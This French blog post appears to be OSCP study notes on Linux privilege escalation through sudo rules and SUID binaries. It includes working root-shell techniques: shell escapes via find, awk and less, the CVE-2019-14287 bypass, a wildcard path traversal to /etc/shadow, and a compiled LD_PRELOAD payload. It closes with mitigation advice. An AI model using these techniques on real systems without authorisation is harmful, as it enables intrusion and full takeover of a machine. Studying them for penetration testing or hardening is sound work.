---
lang: fr
title: "Sudo et SUID : lire la règle avant de chercher un exploit"
permalink: /posts/sudo-and-suid-on-linux/
date: 2026-12-27 10:30:00 +0100
categories: [OSCP Notes, Privilege Escalation]
tags: [oscp, linux, privilege-escalation, sudo, suid]
description: "Ce que permet chaque ligne de sudo -l, quels binaires SUID méritent l'attention, et pourquoi un détournement de PATH échoue souvent."
---

## Quand l'utiliser

Avec un shell sous Linux, parmi les toutes premières vérifications. Ces deux mécanismes existent pour donner des droits : une erreur de réglage n'est donc pas une faille à exploiter, mais une permission à utiliser.

## Commandes rapides

```bash
id
sudo -l
sudo --version | head -1
find / -perm -4000 -type f -exec ls -l {} + 2>/dev/null
getcap -r / 2>/dev/null
```

Relancez `sudo -l` chaque fois que vous trouvez un mot de passe ou changez d'utilisateur : la réponse diffère pour chaque compte.

## Comment ça marche

### Lire sudo -l

```text
User lab may run the following commands on srv01:
    env_keep+=LD_PRELOAD
    (root) NOPASSWD: /usr/bin/find
    (www-data) /usr/bin/python3 /opt/app/report.py
    (ALL, !root) /bin/bash
```

| Ligne | Ce qu'elle signifie |
|---|---|
| `(root) NOPASSWD: /usr/bin/find` | s'exécute en root, sans mot de passe : cherchez le binaire sur GTFOBins |
| `(www-data) ... report.py` | s'exécute avec un autre utilisateur. Pouvez-vous modifier le script, son dossier ou un module qu'il importe ? |
| `env_keep+=LD_PRELOAD` | votre variable arrive jusqu'au processus root |
| `(ALL, !root)` | n'importe qui sauf root. Sur un sudo antérieur à 1.8.28, `sudo -u#-1` contourne la règle (CVE-2019-14287) |

Beaucoup de programmes courants peuvent en lancer un autre. Depuis `less`, tapez `!/bin/sh` :

```bash
sudo find . -maxdepth 0 -exec /bin/sh \;
sudo awk 'BEGIN {system("/bin/sh")}'
sudo less /etc/hosts
```

Un joker dans la règle l'élargit beaucoup : `/usr/bin/cat /var/log/*` accepte aussi `/var/log/../../etc/shadow`.

### LD_PRELOAD

Si la variable est conservée, une bibliothèque chargée avant le programme s'exécute en root :

```c
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor)) static void init(void) {
    unsetenv("LD_PRELOAD");
    setresuid(0, 0, 0);
    execl("/bin/bash", "bash", NULL);
}
```

```bash
gcc -fPIC -shared -o /tmp/x.so x.c
sudo LD_PRELOAD=/tmp/x.so /usr/bin/find
```

Cela ne marche **pas** sur un binaire SUID : le chargeur ignore la variable dans ce cas.

### SUID : trier avant de chercher

`passwd`, `su`, `mount` ou `sudo` sont SUID partout. Ce qui compte est ce qu'aucun paquet n'a installé :

```bash
dpkg -S /usr/local/bin/backup
strings /usr/local/bin/backup | grep -E "^[a-z]+ |system|exec"
ltrace /usr/local/bin/backup 2>&1 | grep -E "system|exec|setuid"
strace -f -e trace=openat,execve /usr/local/bin/backup 2>&1 | grep ENOENT
```

Trois questions sur un binaire maison :

1. Appelle-t-il une commande **sans son chemin complet** ? Votre `PATH` décide peut-être de celle qui s'exécute.
2. Charge-t-il une **bibliothèque absente** depuis un dossier où vous pouvez écrire ?
3. Prend-il un nom de fichier qu'il lit ou écrit en root ?

### Pourquoi le détournement de PATH échoue parfois

Le programme appelle souvent `system()`, qui passe par `/bin/sh`. Si les identités réelle et effective diffèrent, Bash et les versions récentes de Dash abandonnent les privilèges. Le détournement exécute alors votre commande, mais avec votre compte. Il fonctionne quand le programme appelle d'abord `setuid(0)`, ce que montre `ltrace`.

De plus, c'est **votre** `PATH` seulement si **vous** lancez le programme. Dans une tâche planifiée de root, c'est celui de root qui compte.

## Erreurs fréquentes

- **`bash` sans `-p`.** Une copie SUID de Bash renonce à ses droits sans cette option. Vérifiez `euid=0` avec `id`.
- **SUID sur un script.** Linux ignore ce bit sur les scripts.
- **Compiler un exploit trop tôt.** Lisez la version, puis le journal du paquet : les distributions corrigent des failles sans changer le numéro principal.
- **Oublier `secure_path`.** Avec cette option, active par défaut sous Debian, sudo remplace votre `PATH`.

## Détection et atténuation

- Dans `sudoers`, donner des chemins complets et des arguments fixes, sans joker, et éviter éditeurs, afficheurs et interpréteurs.
- Utiliser `NOEXEC` quand un programme ne doit pas en lancer un autre.
- Retirer les bits SUID inutiles, monter `/tmp` et `/home` avec `nosuid`, et suivre les changements avec une liste de référence.
- Mettre sudo à jour : la version 1.9.17p1 corrige CVE-2025-32462 et CVE-2025-32463.

## Références

- [GTFOBins](https://gtfobins.github.io/)
- [sudo : avis de sécurité](https://www.sudo.ws/security/advisories/)
- [MITRE ATT&CK T1548 : Abuse Elevation Control Mechanism](https://attack.mitre.org/techniques/T1548/)
